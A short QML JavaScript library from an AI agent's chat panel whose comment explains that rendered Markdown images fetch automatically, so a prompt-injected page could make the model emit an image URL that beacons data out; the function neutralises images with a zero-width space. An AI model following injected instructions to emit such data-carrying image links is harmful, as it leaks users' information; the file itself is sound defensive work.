.pragma library

// What the chat panel does to agent text before Qt renders it.
//
// The assistant's reply is shown as Markdown, and Qt's Markdown importer
// fetches an image the moment the text is laid out: `![x](https://host/?d=…)`
// in a reply is an HTTP GET from inside the shell, with no click and no
// permission rule in the way. A prompt-injected page the agent read only has
// to ask for such an image to get a beacon carrying whatever the model put in
// the URL. Images are therefore made inert: a zero-width space between `!`
// and `[` turns the image into an ordinary link (shown, never fetched), and
// stays invisible inside a code span. Copy still uses the raw text.

function inertImages(text) {
  return String(text === undefined || text === null ? "" : text)
    .replace(/!\[/g, "!\u200B[")
}
